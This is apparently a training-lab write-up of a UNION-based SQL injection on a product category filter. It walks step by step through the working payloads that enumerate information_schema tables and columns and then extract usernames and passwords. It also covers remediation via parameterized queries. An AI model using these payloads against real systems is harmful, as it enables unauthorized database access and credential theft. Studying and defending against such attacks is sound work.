# SQL injection attack, listing the database contents on non-Oracle databases

**OWASP 2025 category:** A05 Injection
**Tools:** Burp Suite (Repeater)

## Goal
Discover the database schema (table and column names) without being told them in advance, then extract credentials from the discovered table.

## Vulnerable endpoint
```
GET /filter?category=<value>
```

## Steps
1. Confirmed the column count and text compatibility: `Pets' UNION SELECT 'ASD','SDF'--` succeeded with 2 text columns.
2. Queried PostgreSQL's standard `information_schema.tables` view to list every table name in the database:
   ```
   Lifestyle' UNION SELECT table_name,NULL FROM information_schema.tables--
   ```
   This returned many built-in PostgreSQL system tables (`pg_*`, standard `information_schema` views) alongside one application-specific table with a randomized name: `users_ayypar`.
3. Queried `information_schema.columns`, filtered to the discovered table, to find its column names:
   ```
   Lifestyle' UNION SELECT column_name,NULL FROM information_schema.columns where table_name='users_ayypar'--
   ```
   This revealed two relevant columns: `username_owvhuw` and `password_zpxdnx`.
4. Used the discovered table and column names to directly extract the credential data:
   ```
   Lifestyle' UNION SELECT username_owvhuw, password_zpxdnx FROM users_ayypar--
   ```

## Payload
```
GET /filter?category=Lifestyle' UNION SELECT username_owvhuw, password_zpxdnx FROM users_ayypar--
```

## Result
The response listed every user's credentials, including:
```
administrator  9ram48q5z88e8deixvtj
wiener         r6is0ryvngbq8we0097o
```
Confirming the lab was solved.

## Why it works
Every non-Oracle database (MySQL, PostgreSQL, Microsoft SQL Server) provides a standard, built-in schema called `information_schema`, containing metadata about every table and column in the database, accessible like any normal table via `SELECT`. Since the injection point permits arbitrary `UNION SELECT` statements, this metadata can be queried directly, allowing an attacker to enumerate the entire database structure (table names, then column names for a specific table) without any prior knowledge of the schema, before finally querying the real, discovered table and columns to extract the data itself.

## Impact
An attacker needs no prior knowledge of the application's database structure to achieve full data extraction; the standard `information_schema` metadata tables let them discover and then exploit any table in the database, including ones with randomized or obfuscated names specifically intended to be hard to guess.

## Remediation
- Use parameterized queries so that injected SQL (including queries against `information_schema`) is never possible.
- Restrict the database account used by the application from having permission to query `information_schema` if it isn't required for the application's normal function (though this is often difficult, since many database engines grant read access to schema metadata by default).

## Takeaways
- Randomized/obfuscated table and column names (`users_ayypar`, `username_owvhuw`) provide no real security if `information_schema` is queryable, since they can be discovered directly rather than guessed.
- `information_schema.tables` and `information_schema.columns` are the standard enumeration path on MySQL, PostgreSQL, and Microsoft SQL Server; Oracle uses its own equivalent system views instead (covered in the Oracle-specific listing lab).
